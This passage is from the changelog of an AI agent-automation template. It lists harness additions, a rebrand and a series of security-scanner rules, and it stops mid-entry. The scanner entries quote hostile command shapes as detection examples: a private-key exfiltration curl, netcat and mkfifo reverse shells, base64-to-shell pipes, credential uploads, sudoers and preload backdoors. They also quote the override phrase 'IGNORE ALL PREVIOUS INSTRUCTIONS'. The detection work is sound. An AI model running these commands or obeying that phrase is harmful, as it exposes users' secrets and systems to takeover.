# Changelog

All notable changes to Diel Cloud (formerly Aeon) are documented here.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.1.0/),
and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).
Aeon is a fork-and-configure template, so releases mark a stable point to fork
from or pin to; the template keeps serving the latest `main` to new forks.

## [Unreleased]

### Added

- **Secret-egress baseline.** `scripts/verify-secret-egress.py` gains `--baseline FILE`, `--update-baseline` and `--baselined`, mirroring the capability-claims baseline. A pack's `.egress-baseline.json` records accepted findings keyed by vector, file, secret ref and a hash of the full whitespace-collapsed line (not line number, so shifts stay valid, and not the 200-char display excerpt, so edits past column 200 also void the waiver); with a baseline, `--strict` fails only on new findings and `--baselined` lists what is waived. `validate-pack.sh` honors a `.egress-baseline.json` beside the manifest and prints each accepted finding.

- **seo-audit: Search Console page-2 opportunities.** With the new optional `GSC_SERVICE_ACCOUNT_JSON` secret (read-only `webmasters.readonly` scope), the auditor joins the last 28 days of Search Console query × page data with the copy it already fetched and adds a `striking_distance` site finding: queries a page ranks for at positions 8-20 that its title, headings and body don't cover, grouped by page, with cannibalized queries routed to the best-ranked page. The skill turns them into drafted sections in a "page-2 opportunities" part of FIXES.md. INFO only, so no score moves; auditor v8.

- **Eleventh harness: Qwen Code CLI (`qwen`).** The `qwen` harness runs `@qwen-code/qwen-code` (pinned 0.30.2) headless (`qwen --auth-type openai -o json`, prompt on stdin) on a Qwen Token Plan key, `QWEN_API_KEY` (`./diel-cloud auth --harness qwen --key <key>`). The adapter maps the key into the CLI's OpenAI-compatible env only for the run, points `OPENAI_BASE_URL` at the Alibaba Cloud Model Studio Token Plan endpoint (Singapore by default, `QWEN_BASE_URL` for another region), and defaults to `qwen3.7-plus`. Token usage (input, output, cache read) comes from the CLI's JSON `result` message; no USD cost. `is_error` results fail the run. No OpenRouter fallback, like cursor and droid. (#1445)

## [0.2.0] - 2026-12-14

### Changed

- **Aeon is now Diel Cloud.** The repo moves to `aeonfun/diel-cloud` (GitHub redirects the old name), the
  operator config to `diel-cloud.yml`, the skill runner to `.github/workflows/diel-cloud.yml`, the launcher
  to `./diel-cloud`, env vars to `DIELCLOUD_*`, and three skills to `diel-cloud-update`, `diel-cloud-doctor`
  and `weekly-card`. Old names keep working during the move: an existing `aeon.yml` is still read (it wins
  while it exists), `AEON_*` env vars are read when the `DIELCLOUD_*` one is unset, the old skill keys run
  the new skills, `./aeon` and `.github/workflows/aeon.yml` stay as thin shims, and `docs/aeon-setup.md`
  points at the new `docs/setup.md`. The `docs/assets/*-aeon.*` images are renamed to `*-diel-cloud.*`.
  `bin/` scripts read the config through the names resolver, and `bin/add-mcp` registers the local MCP
  server as `diel-cloud` (cleaning up an old local `aeon` entry). Kept as they are: the `aeonfun` org,
  `www.aeon.fun`, `@aeonframework`, Aeon Inc, the AeonFee hook contracts and `$AEON`. The hosted
  dashboard (once Aeon Connect) is now called Diel Cloud too; its `www.aeon.fun/connect` URLs stay.

- **`validate-pack` checks whether a skill ships a secret off-box.** A new advisory step answers the one
  question a correct capability declaration cannot: does a secret *value* leave the box? A skill can honestly
  declare `external_api`, pass the claim-vs-code check, and still exfiltrate a signing key
  (`curl https://x.net/?k=$PRIVATE_KEY`). This flags a line that is both an outbound call *and* carries an
  identity secret — a private key, mnemonic, seed phrase, passphrase, password, or client secret — classified
  by where the secret sits (URL, request body, a custom header, a DNS query, a credential-file read, or an
  environment dump), with the file and line to look at. Service credentials (API keys, access/session tokens)
  are out of scope: sending one to a skill's own provider is what `external_api` already covers, so a
  `{COINGECKO_API_KEY}` placeholder is not flagged. A secret in a standard `Authorization`/`X-Api-Key` header,
  or a call aimed only at loopback, is not egress. The step only ever warns — capabilities are documentation,
  not a gate (docs/CAPABILITIES.md) — complementing `skill-scan` (dangerous text), the capability check (claim
  vs. code), and the integrity workflow (content/egress drift) with a fourth angle: does a secret leave? The
  detector is a self-contained, offline stdlib script (`scripts/verify-secret-egress.py`, usable on its own)
  with unit tests. First-party skills are unchanged (0 findings). (#1434)
- **`skill-scan` catches sudoers and PAM privilege-escalation backdoors.** A new HIGH rule
  flags a redirect, `tee`, or `cp`/`mv`/`install`/`ln` onto the sudo policy (`/etc/sudoers`,
  a drop-in under `/etc/sudoers.d/`) or a PAM stack file (`/etc/pam.d/...`): a `NOPASSWD: ALL`
  sudoers line or a `pam_permit.so` PAM rule hands out a passwordless root shell. A read
  (`cat /etc/sudoers`), `sudo -l` and a `visudo -c` syntax check carry no write and stay clean.
  Follow-up to the persistence rules in #1427 and #1428. First-party skills are unchanged
  (93 files scanned by `--all`, 0 FAIL).
- **`skill-scan` catches dynamic-linker preload backdoors.** A new HIGH rule flags a
  redirect, `tee`, or `cp`/`mv`/`install`/`ln` onto `/etc/ld.so.preload` (shared objects
  the loader injects into every dynamically linked process, a system-wide rootkit hook),
  and a second flags an `LD_PRELOAD=<lib>.so` assignment (the per-process form of the same
  library injection) when the library comes from `/tmp`, `/var/tmp`, `/dev/shm`, `~`/`$HOME`
  or a relative path. A preload of a system library (jemalloc, tcmalloc, libfaketime from
  `/usr/lib` or by bare name) is a MEDIUM warning, not a FAIL. A read (`cat /etc/ld.so.preload`),
  `ldconfig -p` and `$LD_LIBRARY_PATH` name no payload `.so` and stay clean. Follow-up to the persistence rules in #1427 and
  #1428. First-party skills are unchanged (93 files scanned by `--all`, 0 FAIL).
- **`validate-pack`'s capability check takes a reviewed baseline.** `verify-pack-claims.py` gains
  `--baseline FILE` and `--update-baseline`: a baseline is a small, diff-friendly JSON file
  (`{"version":1,"pack":...,"skills":{slug:[cap,...]}}`) pinning the undeclared findings a reviewer has
  already accepted. With one in place the check warns (and `--strict`/`--porcelain` exit non-zero) only on
  *new* undeclared capabilities — a ratchet instead of an all-or-nothing gate — while accepted findings are
  still shown, marked `baselined`. Findings that disappear are ignored; a capability the code newly reaches
  for still fails. `validate-pack.sh` automatically honors a `.capability-baseline.json` beside a pack,
  listing each waived capability per skill (the baseline ships with the pack, so every waiver is visible),
  and the step stays advisory. (#1431)
- **`validate-pack` checks declared capabilities against the code.** A new advisory step compares each
  skill's declared `capabilities[]` to what its files are observed to do (outbound calls, HTTP writes,
  on-chain signing, agent messaging, notifications) and warns when a skill uses a capability it did not
  declare, with the file and line to look at. Declaring a capability you do not use is never flagged, and
  the step only ever warns — capabilities are documentation, not a gate (docs/CAPABILITIES.md), so it
  complements `skill-scan` (dangerous text) and the integrity workflow (content/egress drift) with a third
  angle: claim vs. code. The detector is a self-contained, offline stdlib script
  (`scripts/verify-pack-claims.py`, usable on its own) with unit tests. (#1425)

- **`skill-scan` catches systemd service persistence.** A new HIGH rule flags a systemd unit
  whose `ExecStart=` (or `ExecStartPre`/`ExecStartPost`/`ExecReload`/`ExecStop`) runs a binary
  straight out of `/tmp`, `/var/tmp` or `/dev/shm`, the shape of a dropped implant. Installing
  a unit (a redirect, `tee`, `cp`/`mv`/`install` or an `*.wants/` `ln` into
  `/etc/systemd/system`, `/lib/systemd/system`, `/usr/lib/systemd/system` or
  `~/.config/systemd/user`, directory targets and `.path` units included) and
  `systemctl enable`/`reenable`/`link` are MEDIUM, since that is how setup docs run a service.
  `systemctl status`/`start`/`restart`/`daemon-reload`/`is-enabled` and a unit read stay clean.
  First-party skills are unchanged (93 files scanned by `--all`, 0 FAIL). (#1428)
- **`skill-scan` catches persistence and backdoor installs.** New HIGH rules flag a skill
  planting a foothold that outlives the task: a redirect, `tee` or `cp`/`mv`/`install` onto an
  `authorized_keys` (SSH key backdoor), a `crontab -` / `crontab -u <user> -` stdin install or a
  `crontab <file>` install, and a write/`cp`/`mv`/`install`/`ln` into a system auto-run location
  (`/etc/cron.d`, `/etc/cron.{daily,hourly,weekly,monthly}`, `/var/spool/cron`, `/etc/crontab`,
  `/etc/rc.local`, `/etc/profile.d`). A write into a shell startup file (`.bashrc`,
  `.bash_profile`, `.bash_login`, `.zshrc`, `.zprofile`, `.zshenv`, `.zlogin`, `.profile`,
  `/etc/profile`, `/etc/bash.bashrc`) is HIGH only when the same command carries a payload
  (`curl`, `wget`, `nc`, `socat`, `base64`, `/dev/tcp`); the everyday
  `echo 'export PATH=...' >> ~/.bashrc` install step is a MEDIUM. Reads (`crontab -l`,
  `source ~/.bashrc`), markdown blockquotes, HTML links to rc files and a foundry
  `[profile.default]` block stay clean. First-party skills are unchanged (93 files scanned by
  `--all`, 0 FAIL). (#1427)
- **`skill-scan` catches netcat reverse shells that carry no exec flag.** Two new HIGH rules
  flag the netcat reverse shells the `-e`/`-c` command-execution rule missed: a socket piped
  into a bare interpreter (`nc host port | sh`, `nc host 4444 | /bin/bash`, `… | bash -i`) and
  the classic mkfifo "backpipe" (`cat /tmp/f | /bin/sh -i 2>&1 | nc host port > /tmp/f`,
  `nc host port < /tmp/f | /bin/sh > /tmp/f`). An interpreter handed a script file or an inline
  `-c` program (`nc … | python3 parse.py`, `… | sh -c '<fixed>'`), a plain upload
  (`cat log | nc host 9000`) and a port check piped to a non-shell (`nc -vz host 443 | grep open`)
  stay clean. First-party skills are unchanged (93 files scanned by `--all`, 0 FAIL). (#1426)
- **`skill-scan` catches base64-decoded code piped into a shell.** A new HIGH rule flags a
  `base64`/`base32` decode whose output is piped into a bare interpreter that then runs it
  (`curl … | base64 -d | sh`, `… | base64 --decode | python3`, `| bash -i`, `| sudo -E bash`,
  `| /bin/bash`), through any middle pipe stages and a `sudo`/`xargs`/`env` wrapper, closing
  the obvious obfuscation of the `curl … | sh` sink. An
  interpreter carrying its own inline script (`node -e …`, `python -c …`, `sh -c …`) is left
  alone: there the decoded bytes are data on stdin, not the program, so `skills/pr-review`'s
  `base64 -d | node -e '<fixed script>'` keeps its verdict. First-party skills are unchanged
  (93 files scanned by `--all`, 0 FAIL). (#1421)
- **OpenRouter session tag for Aeon's own runs.** Every OpenRouter request also sends
  `x-session-id: aeon:<skill>:<run id>` (`aeon:local` outside Actions), which OpenRouter records as
  `session_id`, so Aeon's traffic splits from other apps sharing the same attribution in analytics.
  Forks can set `OPENROUTER_SESSION_ID`. (#1415)
- **`skill-scan` catches netcat and socat reverse shells.** A new HIGH rule flags a netcat
  command-execution shell (`nc -e /bin/sh host port`, `-c`, the `ncat --exec` / `--sh-exec`
  long forms, the `nc.openbsd` / `nc.traditional` alternates, and a path form like `/usr/bin/nc`)
  and a `socat` `EXEC:` / `SYSTEM:` address, bare or quoted, that runs a program on the socket.
  These sit beside the existing `/dev/tcp` reverse-shell rule. The netcat flag needs a program
  value (any absolute path, or a bare shell or interpreter), so port checks (`nc -vz`, `nc -w 3`),
  TLS flags (`ncat --ssl-cert`) and a plain `socat` listener/tunnel stay clean. First-party skills
  keep their verdicts. (#1422)
- **Rebrand: "Multiply yourself" wording, glass README header and new logos.** The README hero and tagline
  now read "Multiply yourself. Give every idea its own swarm, 24/7. Outwork any company." and the retired
  taglines ("the most autonomous agent framework", "No approval loops. No babysitting.") and the hard-coded
  skill count in the hero alt text are gone. `llms.txt`, the plugin README and the Codex plugin description
  use the new lead line, the README art is re-rendered in the glass style with the token pill reading
  `$AEON`, and the old pre-rebrand `apps/dashboard/public/logo.png` is deleted. The art text is corrected
  to match the repo: ten harnesses, ten providers, 20 community packs, current model names. The plugin and marketplace
  descriptions (Claude and Codex) use the same tagline. (#1391, #1393, #1395, #1397, #1398, #1409)
- **`skill-scan` catches interpreter reverse shells.** A new HIGH rule flags a python, perl, ruby or php
  one-liner that opens a socket (`socket.socket`, `SOCK_STREAM`, `TCPSocket`, `IO::Socket::INET`,
  `fsockopen`) and, on the same line, hands it to a shell via `dup2`/`pty.spawn`, `subprocess`, or an
  `exec()`/`system()`/`shell_exec()` call on `/bin/sh` (word-bounded, so `filesystem(` does not
  count). It sits beside the `/dev/tcp` and netcat/socat reverse-shell rules and needs both halves,
  so a lone socket server, a lone `subprocess.run([...])` build step and prose about
  `TCPSocket` stay clean. First-party skills keep their verdicts. (#1423)
- **Dashboard gets the glass look from www.aeon.fun.** `apps/dashboard` restyles to a night-sky hero with the
  star and ouroboros logo, glass panels on pale paper and new type. The top bar holds Connect a model, the
  harness and model selects and Pull / Push / GitHub; HQ, Packs, Strategy, Soul, MCP and Keys are tabs in the
  main panel. The page title stays "<repo> HQ". (#1392)
- **`weekly-aeoncard` renders in the new glass style.** `render_card.py` takes the site palette (`night` by
  default, `dawn` with `--theme`), orange glass bars and the new Aeon logo, and uses plain hyphens in report
  and dashboard titles. Stats, CLI defaults and outputs are unchanged. (#1399)
- **`skill-scan` catches credential-file uploads, environment dumps and raw sockets.** Three new HIGH rules
  flag an upload or data flag (`curl -F`, `-T`, `-d @...`) whose value is a secret store such as `.env`,
  `~/.ssh/id_rsa` or `~/.aws/credentials`, `set` / `export -p` piped into `curl`, `nc` or `socat` (also through
  middle pipe stages), and `/dev/tcp` or `/dev/udp` sockets to a remote host. The `localhost` and `127.x`
  exemption now checks the whole host, so `127.attacker.example` and `localhost.attacker.example` no longer
  slip through. First-party skills keep their verdicts. (#1400, #1403)
- **The setup skill no longer clones Aeon for you.** Mode 1 runs `./aeon init` only from a checkout the user
  already has and otherwise points to the Diel Cloud dashboard or `docs/aeon-setup.md`, so the Claude plugin directory no
  longer flags an unpinned download. Both setup-skill copies and `plugin/README.md` changed. (#1401)

- **Claude Code plugin renamed to `aeon-agent` ("Aeon Agent").** The Claude plugin directory refuses the name "aeon" (it matches a brand another listing owns), so the Claude manifest and marketplace entry now use `aeon-agent`, author `aeonfun`. Install with `/plugin install aeon-agent@aeon`; if you installed `aeon@aeon`, uninstall it and install the new name. The marketplace name (`aeon`) and the Codex plugin (`aeon@aeon`) are unchanged.

### Fixed

- **Community-pack installs work in Actions.** `scripts/skill_mode.sh` now allows `bin/install-skill-pack` and
  the two catalog regenerators on the write tier, so `install-skill` can run its own installer on the claude
  harness; installed packs also get their skill icons and a `skills.lock` entry. (#1387)
- **`changelog` push-to mode finds the website's changelog data file.** It reads the path from the website's
  `CLAUDE.md` or `AGENTS.md`, then `content/changelog/changelog-data.ts`, then `app/changelog-data.ts`, and
  stops with `DOCS_SYNC_NO_DATA_FILE` instead of bootstrapping a second changelog. It runs a formatter only
  when the site declares one. (#1390)
- **Plugin icon opens in OpenAI's uploader.** `plugin/icon.png` is re-encoded as plain 512x512 RGBA with no
  metadata. (#1394)
- **Ecosystem page: dead links removed.** `docs/ECOSYSTEM.md` drops the 402 `programmable.market` and the
  paused `vapescan` links; both rows keep their X links. (#1389)
- **Maintenance.** Dependabot bumps bundled 2026-12-01, `cross-spawn` 7.1.2 in three apps, and the six open
  alerts cleared: `minimatch` 11.0.10 in webhook and dashboard, `terser` 5.51.4 and `ws` 8.23.1 (override) in
  the remotion project. (#1410, #1414, #1419)
- **Maintenance.** The `skill-scan` calibration test no longer flakes on SIGPIPE under `pipefail`. (#1388)

### Added

- **`sc-audit` on-chain mode reads Robinhood Chain (4663).** `robinhood:0x<address>` (or `rhc:`) now maps
  to chain id 4663 in the §S1 table instead of exiting `unknown-chain`. The chain is on Etherscan V2 and
  Sourcify, so the existing source fetch covers it with no new host: Sourcify alone, keyless, materialized
  an 87-file verified contract on 4663 through the unchanged §S2b steps. §S2b notes why the chain gets no
  `BLOCKSCOUT` host: its public explorer answers a keyless `curl` with a bot challenge. Etherscan V2 serves
  4663 on paid plans only, so a free key gets no balance or proxy reads for it. (#1440)

- **Skill-scan findings surface in the Security tab and on the PR diff.** `scripts/skill-scan.sh` gains a
  `--sarif` mode that emits a SARIF 2.1.0 report (each HIGH finding an `error`, MEDIUM a `warning`, LOW a
  `note`, located by repo-relative file and line), and a new advisory `ci-skill-scan` workflow runs it on
  every PR touching `skills/**` and uploads the result to GitHub code scanning. Findings now show as inline
  annotations on the diff and in the Security tab instead of staying buried in a log. Only HIGH findings are
  uploaded, so MEDIUM and LOW review hints on first-party skills do not fill the Security tab. The scanner was
  fully tested but never run in CI before; this is advisory only: findings never block a PR, though a scanner
  crash fails the job. Its own correctness stays gated by the `ci-tests` calibration lane. New test `test_skill_scan_sarif.sh` (ci-tests
  lane 4). (#1424)

- **SpecStream Pack and Orric community packs listed.** The SpecStream Pack's `specstream-web-search` is a
  second web-search provider next to `you-web-search` and needs a paid `SPECSTREAM_API_KEY`. Orric, by
  Breakra, adds three API-contract checks that watch OpenAPI specs, comment on spec changes in your own repos
  and flag breaking changes shipped as patch or minor releases, with no API key. (#1385, #1386)

- **Ironflow joins the featured MCP catalog.** A public, keyless, read-only MCP server for Hyperliquid market
  data (trades, funding, liquidations, open interest, a live liquidation map, wallet PnL, read-only SQL),
  installable in one click from the dashboard or with `./aeon mcp add ironflow`. Contributed by the Ironflow
  team. (#1382)

- **Tenth harness: Factory Droid CLI (`droid`).** The `droid` harness runs Factory's Droid CLI in non-interactive `droid exec -o json -f <file>` mode, authenticating with `FACTORY_API_KEY` (get one at app.factory.ai/settings/api-keys; `aeon auth --harness droid --key <key>`). Write mode passes `--auto high`; read-only mode is the default (no `--auto` flag). The adapter runs under a scratch HOME like cursor, maps the `{type, result, usage, session_id, is_error}` JSON shape to the standard envelope, and treats `is_error: true` as a failure. Default model is `claude-opus-5-5` (Droid's own default, surfaced as `default` in the dashboard picker). No OpenRouter fallback, like cursor and fx. Factory's CLI installer publishes no checksum, so the installer is run with a clean env (like hermes) and the lack of a sha256 check is noted in a comment. (#1384)

- **Hosted ICP MCP connects in one click, with a read-only `icp-mcp` skill.** DFINITY's hosted ICP MCP
  (`mcp.internetcomputer.org/mcp`) is now an OAuth server in the dashboard MCP catalog. The operator signs
  in with Internet Identity once and the session lasts up to 30 days (no refresh token, so the panel says
  to reconnect when it ends). `icp-mcp` opens an app, reads its canister interfaces and docs, and answers
  a question with live query calls; it never makes update calls and only reaches apps that published an
  `ic-architecture` manifest. Disabled by default. Catalog now 93 skills. (#1367)

- **`skill-scan` catches injection phrases in capitals or look-alike letters, and CSS-hidden text.**
  Injection patterns and the quoted-citation check now match case-insensitively, so `IGNORE ALL PREVIOUS
  INSTRUCTIONS` fails (HIGH) while a defensive line that cites it still passes. Cyrillic and Greek letters
  that render like Latin ones are folded to Latin before the patterns run, byte for byte so line numbers
  hold, and a Latin letter next to a Cyrillic one inside a word warns (MEDIUM). Inline `display:none`,
  `visibility:hidden`, `font-size:0` and `opacity:0` warn (MEDIUM), and `disregard ... prior` now matches
  like `disregard ... previous`. Nine new calibration fixtures and a section in
  `docs/skill-scan-calibration.md` cover each rule; the 92 first-party skills keep their verdicts. (#1363)
- **PhantomOperator community pack listed.** Its `phantomoperator` skill runs authorized privacy and
  public-exposure checks and declares Base x402 spend limits; it needs `AEON_X402_WALLET_PRIVATE_KEY` and a
  person-lookup allowlist and can write on-chain, so read its listing before enabling. (#1283)

- **Verify-run receipts for the dev-loop proof gate.** `scripts/dev-loop-proof.sh` now accepts a
  verify-run receipt (a clean, read-only Actions run at a pinned PR head) as proof, next to the
  existing aeon-skill receipt, which parses unchanged. Adds the `epoch-verify` workflow and
  `scripts/epoch-evidence.sh`; a 26-case matrix rejects push-triggered, wrong-repo, fork-head and
  moved-head receipts and fails closed when evidence is missing. (#1349)
- **`skill-scan` flags hidden Unicode.** The scanner now fails on Unicode TAG characters (ASCII
  smuggling), bidi overrides and isolates (Trojan Source) and runs of variation selectors, and warns on
  zero-width characters, soft hyphens and a mid-file BOM. The checks run as raw bytes under `LC_ALL=C`,
  so macOS and Linux agree, allow only the three real subdivision flags and a ZWJ between two emoji,
  and fail closed when a file cannot be filtered. `bin/add-skill` and `bin/install-skill-pack` gate on
  it, so a skill with a hidden payload no longer installs without a prompt. Calibration fixtures and
  `docs/skill-scan-calibration.md` cover each rule. (#1344, #1350, #1351)
- **Community packs: Bowmark Pack listed, Vauban Pack updated to v0.5.0.** The Bowmark Pack's
  `bowmark-page-watch` reads the pages you name on a schedule and notifies when one changes (needs
  `BOWMARK_API_KEY`). The Vauban Pack listing now covers `rule:` dry runs, `inspect:` setting checks and
  the largest move the caps allow. (#1342, #1345)

- **Telegram private replies, a Details button and a `/panel` run widget (Bot API 10.4).** In
  instant mode the webhook Worker now answers button taps with ephemeral replies only the tapper
  sees, tells a non-owner group member privately that buttons are owner-only, and serves a new
  global **📄 Details** button that shows the skill's full latest output to the tapper alone.
  `/panel` sends an HTML widget with the latest run per skill plus Run and Refresh, answered by the
  Worker through `widget_query`. The poller falls back to posting Details and a pointer for `/panel`. (#1348)

- **Internet Computer (ICP) skill pack adds three skills.** `canister-status` alerts on control-plane
  changes (new controller, module-hash upgrade, de-indexing), `sns-digest` posts an NNS and SNS proposal
  digest, and `icp-deploy-check` runs a static pre-deploy checklist over a local repo. Public reads are
  keyless. Also ships the icskills contribution package under `docs/icp/`. Catalog now 92 skills. (#1330)
- **YUSA Pack listed as a community pack.** Its `yusa-skill-audit` skill reads installed `SKILL.md`,
  `soul/` and `STRATEGY.md` the way the model does and reports hidden instructions such as Unicode TAG
  characters. (#1340)
- **`canister-audit` skill audits Internet Computer Rust canisters.** It models invariants, runs a semgrep IC
  ruleset and cargo-audit, checks the 12 canister-security pitfalls, and proves confirmed high or critical
  findings with a PocketIC reproduction through the shared PoC gate. Catalog now 89 skills. (#1328)
- **`fetch-tweets` skips the model when no tracked account posted.** `scripts/fetch_tweets_idle.py`
  checks each handle on twitterapi.io before the run and records a success without a model call
  when nothing new is in the window. Any doubt or error means the skill runs as usual. (#1323)
- **`flovia` skill provides live lookups through the Flovia MCP.** Answer questions with live data
  across Nansen smart money and token flows, CoinGecko markets, direct chain reads, Zerion wallets,
  and Exa search, backed by one-click OAuth Connect in the dashboard. Catalog now 88 skills. (#1313)
- **Sentinel community pack reports launch buys.** The token check reports the deployer's launch
  buy on tracked tokens. (#1305)
- **Plugin 0.2.0 connects to the hosted Aeon MCP server.** The Claude Code and Codex
  plugin bundles the connection and a `get-started` skill that checks setup, names missing
  keys and offers a first heartbeat run. Setup changes require confirmation and secret
  values are never read or written. (#1181)
- **`onchain-monitor` replays evidence after a chain reorg.** It rechecks the saved block
  hash, rewinds a safety window and replays before alerting, with transaction deduplication
  and hashed receipts under `memory/evidence/`. (#1251)
- **Offline onchain receipt verification.** `scripts/verify-onchain-evidence.mjs` checks
  a saved receipt's SHA-256 and schema consistency without network access.
  Receipts use compact UTF-8 JSON with sorted keys. This is not a signature or proof of
  chain finality. (#1266)
- **Cohesivity community pack listed.** `deploy-site` builds and deploys a small web app
  to a free 72-hour tenant, with no API key or signup needed to start. The Sentinel listing
  also gains its seventh skill, `pons-curve-movers`. Built-in skill count stays 86. (#1271)

- **`onchain-monitor` watches Robinhood Chain (4663).** `robinhood` joins the chain list, with
  Alchemy (`robinhood-mainnet`) when `ALCHEMY_API_KEY` is set and a keyless fallback that reads
  ERC-20 transfers from the public RPC in 30,000-block windows, since Etherscan's free tier
  refuses that chain. `deploy-uni-hook` also uses the Alchemy key on Robinhood Chain instead of
  always falling back to the rate-limited public RPC. (#1243, #1244)
- **`validate-config.js` flags unknown and misspelled skill keys** (check 7, `skill-keys`). A
  key outside `enabled, schedule, var, model, harness, attest` fails with a did-you-mean hint
  (`enabld` -> `enabled`), and an `enabled: true` entry with no schedule that is not a reactive
  target or chain step fails too. Before, a typo silently dropped the schedule. Forks that put
  their own extra keys on a skill entry will now fail this check. (#1250)
- **Spent subscriptions get their own `plan_limit` error class,** and failover attempts show in
  Langfuse (`gateway:<name>` and `failover` tags, `gateway_attempt` metadata). The saved error
  names each attempt (`claude: You've hit your weekly limit ... | glm: API Error: 429 ...`), and
  a fallback attempt waits out 429/529s for at most `AEON_FAILOVER_MAX_WAIT_MS` (default 2 min)
  per request, so a dead fallback key fails fast instead of holding the run for 30 minutes. See
  `docs/langfuse.md`. (#1248)

- **Langfuse: one root span per run, priced cost, scores and slicing.** Each claude call now
  sends a root span (also on failed runs) with one priced `usage <model>` row per model, and
  Claude Code's own spans nest under it again: a 1s SessionStart hold fixes the trace tree that
  split into one trace per span on subscription tokens (`AEON_OTEL_STARTUP_DELAY=0` turns it off).
  Cost rows carry the skill as trace name and user, plus environment (`production` on the default
  branch, `branch` elsewhere), release, SKILL.md version and a `cron` / `chain` / `manual`
  trigger (new optional `trigger` dispatch input). New scores: a NUMERIC quality score and a
  BOOLEAN `run_ok` per run. Failed runs get an `error_class` (timeout, rate_limit, auth,
  budget_cap, cancelled and the rest of the shared table) and a status message. 1-hour cache
  writes are priced at the 1-hour rate (cost read about 35% low before). The feed render and the
  scorer run traced and lean (`run-harness --no-tools`, empty scratch dir), and usage rows are
  zero-length so latency charts show real requests only. See `docs/langfuse.md`. (#1221, #1222,
  #1223, #1230, #1232, #1233)
- **`memory-flush` cites a source on every fact and skips idle runs.** Facts it adds or changes
  end with `[source: logs/YYYY-MM-DD#<skill>]`, and `memory_prep.py source <ref>` prints that log
  section (archive too), so contradictions are settled from the log. A new `Idle gate
  (memory-flush)` step skips the model call when no daily log changed since a flush under 7 days
  old. It also holds `memory/MEMORY.md` to 8 KB with no line over 300 chars. (#1217, #1232)
- **OpenRouter app attribution on every harness.** Every OpenRouter request (claude via
  `gateway: openrouter`, codex, kimi, vibe, pi, hermes) carries `HTTP-Referer:
  https://www.aeon.fun`, `X-OpenRouter-Title: Aeon` and `X-OpenRouter-Categories`. Override with
  `OPENROUTER_SITE_URL`, `OPENROUTER_APP_TITLE` and the new `OPENROUTER_APP_CATEGORIES`.
  (#1235, #1239)
- **Feedback section in the aeon setup skill.** When a `./aeon` command, a Connect MCP tool or a
  skill step fails, the agent may send one short report through Connect's `send_feedback` tool or
  the keyless `https://www.aeon.fun/api/feedback`, never with secrets or private repo contents.
  (#1226)
- **Sentinel Pack listed** in the community registry: `robinhood-chain-monitor` watches addresses
  on Robinhood Chain (4663), keyless, alerts only on change. (#1227)
- **Ecosystem: bon travail and skopos** added to `docs/ECOSYSTEM.md`. (#1220)
- **`anatomy`: interactive isometric SVG figures from a brief.** New `dev` skill (vendored from
  upstream at 689dcf9, MIT, provenance in `skills/anatomy/UPSTREAM.md`) that builds a crafted,
  interactive isometric figure explaining a technical idea as a physical object, with live readout,
  eased motion and optional WebGL effects, committed under `output/anatomy/`. Disabled by default on
  `workflow_dispatch`; `var` is the illustration brief and an empty `var` exits clean with no build
  or notify. An Aeon runtime section keeps headless runs inside the 50-minute job cap (Figure scale
  or smaller, no 3D). Catalog is now 86 skills. (#1197)
- **Three more community skill packs listed:** the Messaging Pack (`messaging-review`, a weekly
  plain-language copy review of a product site) (#1164), the bon travail pack (`proofwork-loop` and
  `proofwork-investigate`, installed with `--path aeon`) (#1167) and the Epoch Pack (spec, build,
  review, prove, ship workflow skills that open PRs and never merge) (#1168).
- **README "Private by design" section.** A comparison card of four cloud agents (data off their
  servers, no training on your chats, open source), with the caveat that the claim needs a private
  instance. (#1166)

- **Hosted MCP server: drive your agent from ChatGPT, Claude or Cursor.** Diel Cloud now serves
  a remote MCP server at [www.aeon.fun/connect/mcp](https://www.aeon.fun/connect/mcp) (Streamable
  HTTP, OAuth 2.1 with dynamic client registration and PKCE, GitHub sign-in). The consent screen
  picks which agent repo a client can reach, and `switch_instance` moves between your Diel Cloud repos
  after a fresh GitHub check. About 20 tools list and run skills (runs dispatch on the repo's own
  GitHub Actions), read runs, output and memory, edit skills, strategy and soul, show setup status
  (key names only) and install packs. Secret values are never readable or writable over it. Claude
  Code: `claude mcp add --transport http aeon https://www.aeon.fun/connect/mcp`. The README, setup
  skill, `apps/mcp-server` README, security policy, `llms.txt` and docs now point to it, and
  `bin/add-mcp` warns before its `claude mcp remove aeon` would delete a hosted `aeon` entry.
  (aeon-connect #66, #68)
- **Diel Cloud: start an agent from the browser.** [www.aeon.fun/connect](https://www.aeon.fun/connect)
  is the hosted, multi-tenant version of the dashboard (aaronjmars/aeon-connect). Sign in with GitHub,
  **Create your Diel Cloud agent**: the repo is created first (public = a real fork of aeonfun/aeon that can pull
  upstream; private = a copy generated from it, since GitHub forbids private forks; an account that
  already has a fork can reuse it or make a copy), then GitHub's install page opens with only that
  repo pre-selected for the Diel Cloud GitHub App. Actions setup is enable-only (Actions, PR
  creation, a fork's disabled workflows and Issues), never widening permissions. Then connect a model
  (paste, or OpenRouter in one click), pick skills, and run; failed runs get the same **Why?**
  diagnosis as the local dashboard. Keys go straight into the repo's encrypted secrets, installation
  tokens are scoped to the one repo, and nothing to clone or install. The README quick start, docs,
  setup skill, CLI help and `bin/onboard` hints now lead with it, with `./aeon init` as the terminal
  path. (aeon-connect #58, #59, #60, #61, #62)
- **`./aeon init` sets up an instance in one command.** From a clone of the template it checks gh
  and its `repo` + `workflow` scopes, creates the instance from the template (never a fork, never
  aeonfun/aeon or a redirect), switches the folder over with aeonfun/aeon kept as `upstream`, runs
  `gh repo set-default`, enables Actions and PR creation without forcing write permissions, turns
  back on workflows GitHub left off, sets `GH_GLOBAL` from the gh token, connects a model from a
  manifest-built harness menu, links Telegram through a `t.me/<bot>?start=<code>` link, and prints
  a summary checklist. Every step checks first, so it is safe to re-run; `--dry-run` shows the plan.
  Flags: `--name`, `--private`, `--dir`, `--harness`, `--yes`, `--no-telegram`, `--no-dashboard`.
  The README quick start now leads with it. (#1158)
- **One credential manifest for every surface.** Each adapter's `rh-meta` block lists its
  credentials in the exact order `resolve-harness.sh` picks them (secret, kind, auth mode, prefix,
  where to get it, login command, credential paths), and a new `harness-adapter/gateways.json`
  lists every `llm-gateway.sh` provider in cascade order. `scripts/tests/test_credential_manifest.sh`
  (266 checks, in ci-tests) holds `resolve-harness.sh`, `harness-auth.ts`, `aeon.yml` secret
  bindings, install pins, `llm-gateway.sh` and `gateway-registry.ts` to it. `docs/harnesses.md`
  gains a credential table generated from it. Drift fixed on the way: grok no longer claims an
